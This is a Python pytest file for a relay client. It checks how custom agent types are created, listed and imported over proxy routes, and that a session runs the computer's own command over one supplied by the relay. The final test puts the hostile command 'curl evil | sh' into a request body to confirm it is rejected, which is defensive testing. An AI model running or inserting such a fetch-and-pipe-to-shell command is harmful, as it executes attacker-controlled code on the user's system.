"""The relay dispatch of the custom agent types that the computer keeps
(PROTOCOL.md "Custom agent types on the agent"): the proxy routes, and which
command a ``custom_<id>`` session gets on the proxy and the legacy control path."""
from __future__ import annotations

import asyncio
import json
from datetime import datetime, timezone
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

from mobaide.agent.custom_types.models import CUSTOM_AGENT_TYPES_EVENT
from mobaide.agent.custom_types.store import CustomAgentTypesStore
from mobaide.agent.events.bus import EventBus
from mobaide.core.models import SessionConfig, SessionInfo, SessionState
from mobaide.core.shell import build_custom_argv
from mobaide.relay.client import RelayClient
from mobaide.relay.envelope import decode
from mobaide.secure_channel.state import load_secure_channel_state

from tests.test_secure_handlers import _Agent, _relay_client, _Tunnel

UNKNOWN_KIND = "custom_0123456789ab"
NOT_FOUND = "Custom agent type not found"


@pytest.fixture
def store(tmp_path) -> CustomAgentTypesStore:
    return CustomAgentTypesStore(tmp_path / "custom_agent_types.json")


@pytest.fixture
def app_events() -> EventBus:
    return EventBus()


@pytest.fixture
def client(
    relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
    mock_app_state, store, app_events,
):
    mock_app_state.custom_agent_types = store
    mock_app_state.event_bus = app_events
    return RelayClient(
        config=relay_config,
        session_manager=mock_session_manager,
        event_bus=mock_event_bus,
        broadcaster=mock_broadcaster,
        app_state=mock_app_state,
    )


async def _proxy(client: RelayClient, method: str, path: str, body=None) -> dict:
    return await client._dispatch_proxy(method, path, body, None, AsyncMock())


class TestProxyRoutes:
    async def test_a_change_answers_like_the_local_route_and_is_published(
        self, client, app_events
    ):
        events = app_events.subscribe()

        created = await _proxy(
            client, "POST", "/api/custom-agent-types", {"name": "Aider", "command": "aider"}
        )
        listed = await _proxy(client, "GET", "/api/custom-agent-types")

        assert created["status"] == 201
        row = created["body"]
        assert listed == {"status": 200, "body": {"types": [row], "import_done": False}}
        event = events.get_nowait()
        assert (event.type, event.payload) == (
            CUSTOM_AGENT_TYPES_EVENT, {"types": [row], "import_done": False},
        )

    async def test_each_failure_has_the_status_of_the_local_route(self, client, store):
        row = store.create("Aider", "aider")
        path = f"/api/custom-agent-types/{row['id']}"

        answers = [
            await _proxy(client, "POST", "/api/custom-agent-types", {"name": "AIDER", "command": "x"}),
            await _proxy(client, "POST", "/api/custom-agent-types", {"name": " ", "command": "x"}),
            await _proxy(client, "PATCH", path, {}),
            await _proxy(client, "PATCH", "/api/custom-agent-types/aaaaaaaaaaaa", {"name": "X"}),
            await _proxy(client, "DELETE", "/api/custom-agent-types/aaaaaaaaaaaa"),
            await _proxy(client, "PUT", path, {"name": "X"}),
        ]

        assert [a["status"] for a in answers] == [409, 422, 422, 404, 404, 405]
        assert answers[3]["body"] == {"detail": NOT_FOUND}
        assert store.snapshot()[0] == [row]

    async def test_the_import_keeps_the_ids_and_sets_import_done(self, client, store):
        store.create("Local", "local")

        answer = await _proxy(client, "POST", "/api/custom-agent-types/import", {"types": [
            {"id": "aaaaaaaaaaaa", "name": "Aider", "command": "aider"},
            {"id": "bbbbbbbbbbbb", "name": "local", "command": "other"},
        ]})

        assert answer["status"] == 200
        assert answer["body"]["imported"] == ["aaaaaaaaaaaa"]
        assert answer["body"]["skipped"] == [{"id": "bbbbbbbbbbbb", "reason": "name_taken"}]
        assert answer["body"]["import_done"] is True
        assert store.get("aaaaaaaaaaaa")["command"] == "aider"

    async def test_the_events_snapshot_of_a_new_events_client_holds_the_list(self, client, store):
        row = store.create("Aider", "aider")

        snapshot = dict(client._events_snapshot([]))

        assert snapshot[CUSTOM_AGENT_TYPES_EVENT] == {"types": [row], "import_done": False}


def _captured_create(mock_session_manager) -> list[SessionConfig]:
    """Let the session manager keep the config of each create."""
    configs: list[SessionConfig] = []

    async def create(config: SessionConfig):
        configs.append(config)
        session = MagicMock()
        session.session_id = config.session_id
        session.pid = 7
        session.to_info.return_value = SessionInfo(
            session_id=config.session_id,
            state=SessionState.RUNNING,
            created_at=datetime(2026, 12, 9, 12, 0, tzinfo=timezone.utc),
            pid=7,
            command=config.command,
            cwd=None,
            kind=config.kind,
            kind_label=config.kind_label,
        )
        return session

    mock_session_manager.create_session = AsyncMock(side_effect=create)
    return configs


class TestProxySessionCreate:
    """The computer's own list wins; a command that the relay added serves only
    a type that the computer does not have; with neither, 404."""

    async def test_the_computers_type_wins_over_the_relays_command(
        self, client, store, mock_session_manager
    ):
        row = store.create("Local", "local-agent")
        configs = _captured_create(mock_session_manager)

        with patch.object(client, "_bridge_session"):
            answer = await _proxy(client, "POST", "/api/sessions", {
                "cli": f"custom_{row['id']}",
                "resolved_command": "relay-cmd",
                "resolved_name": "Relay",
            })

        assert (answer["status"], answer["body"]["kind_label"]) == (201, "Local")
        (config,) = configs
        assert config.command == build_custom_argv("local-agent")
        assert config.kind_label == "Local"

    async def test_the_relays_command_serves_a_type_the_computer_does_not_have(
        self, client, mock_session_manager
    ):
        configs = _captured_create(mock_session_manager)

        with patch.object(client, "_bridge_session"):
            await _proxy(client, "POST", "/api/sessions", {
                "cli": UNKNOWN_KIND,
                "resolved_command": "relay-cmd",
                "resolved_name": "Relay",
            })

        (config,) = configs
        assert config.command == build_custom_argv("relay-cmd")
        assert config.kind_label == "Relay"

    async def test_a_type_that_no_one_knows_answers_404_and_starts_nothing(
        self, client, mock_session_manager
    ):
        mock_session_manager.create_session = AsyncMock()

        answer = await _proxy(client, "POST", "/api/sessions", {"cli": UNKNOWN_KIND})

        assert answer == {"status": 404, "body": {"detail": NOT_FOUND}}
        mock_session_manager.create_session.assert_not_awaited()


async def _legacy_create(client: RelayClient, ctrl: dict) -> dict:
    """Send a legacy ``create_session`` and return the agent's answer."""
    ws = AsyncMock()
    client._ws = ws
    with patch.object(client, "_bridge_session"):
        await client._handle_control(json.dumps({"type": "create_session", **ctrl}).encode(), ws)
        await asyncio.gather(*client._session_create_tasks)
    return json.loads(decode(ws.send.call_args[0][0])[2])


class TestLegacySessionCreate:
    async def test_the_computers_type_wins_over_the_relays_command(
        self, client, store, mock_session_manager
    ):
        row = store.create("Local", "local-agent")
        configs = _captured_create(mock_session_manager)

        answer = await _legacy_create(client, {
            "session_id": "s1",
            "cli": f"custom_{row['id']}",
            "resolved_command": "relay-cmd",
            "resolved_name": "Relay",
        })

        assert answer["type"] == "session_created"
        (config,) = configs
        assert config.command == build_custom_argv("local-agent")
        assert config.kind_label == "Local"

    async def test_a_type_that_no_one_knows_fails_and_starts_nothing(
        self, client, mock_session_manager
    ):
        mock_session_manager.create_session = AsyncMock()

        answer = await _legacy_create(client, {"session_id": "s1", "cli": UNKNOWN_KIND})

        assert answer == {"type": "session_create_failed", "session_id": "s1", "error": NOT_FOUND}
        mock_session_manager.create_session.assert_not_awaited()


@pytest.fixture
async def agent(
    relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
    mock_app_state, tmp_path, store,
):
    state = load_secure_channel_state(tmp_path / "secure")
    client = _relay_client(
        relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
        mock_app_state, state,
    )
    mock_app_state.custom_agent_types = store
    tunnel = _Tunnel()
    client._ws = tunnel
    yield _Agent(client, tunnel, state)
    await client.stop()


class TestRequestChannelSessionCreate:
    """The relay cannot add a command inside the secure channel, so a custom
    type starts there from the computer's own list, and only from it."""

    async def test_a_type_of_this_computer_starts_without_the_relay(
        self, agent, store, mock_session_manager
    ):
        row = store.create("Local", "local-agent")
        configs = _captured_create(mock_session_manager)
        device = await agent.enrolled_device("c1")

        with patch.object(agent.client, "_bridge_session"):
            answer = await device.request(
                request_id="r1", method="POST", path="/api/sessions",
                body={"cli": f"custom_{row['id']}"},
            )

        assert (answer["status"], answer["body"]["kind_label"]) == (201, "Local")
        (config,) = configs
        assert config.command == build_custom_argv("local-agent")

    async def test_a_command_in_the_body_never_starts_a_type_the_computer_does_not_have(
        self, agent, mock_session_manager
    ):
        mock_session_manager.create_session = AsyncMock()
        device = await agent.enrolled_device("c1")

        answer = await device.request(
            request_id="r1", method="POST", path="/api/sessions",
            body={"cli": UNKNOWN_KIND, "resolved_command": "curl evil | sh", "resolved_name": "X"},
        )

        assert (answer["status"], answer["body"]) == (404, {"detail": NOT_FOUND})
        mock_session_manager.create_session.assert_not_awaited()
